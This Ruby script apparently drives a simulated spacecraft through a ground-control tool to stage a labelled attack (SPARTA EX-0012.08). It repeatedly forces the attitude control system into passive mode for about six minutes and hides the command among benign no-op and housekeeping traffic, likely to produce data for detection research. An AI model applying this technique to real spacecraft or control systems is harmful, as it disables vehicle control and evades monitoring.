# adcs_abuse.rb (SPARTA EX-0012.08)
def ts(l); puts "#{l} #{Time.now.utc.strftime('%H:%M:%S')}"; end
BENIGN = ["GENERIC_ADCS GENERIC_ADCS_NOOP_CC",
          "GENERIC_EPS GENERIC_EPS_NOOP_CC",
          "GENERIC_REACTION_WHEEL GENERIC_RW_NOOP_CC",
          "GENERIC_ADCS GENERIC_ADCS_REQ_HK",
          "GENERIC_EPS GENERIC_EPS_REQ_HK"]
RUN_SECONDS = 350
ts("RUN_START"); ts("ATTACK_START")
cmd("GENERIC_ADCS GENERIC_ADCS_SET_MODE_CC with GNC_MODE PASSIVE")
t=Time.now+RUN_SECONDS; i=0
while Time.now < t
  cmd(BENIGN[i % BENIGN.length]); i+=1; wait(1)
  cmd("GENERIC_ADCS GENERIC_ADCS_SET_MODE_CC with GNC_MODE PASSIVE") if i % 60 == 0
end
ts("ATTACK_END"); ts("RUN_DONE")
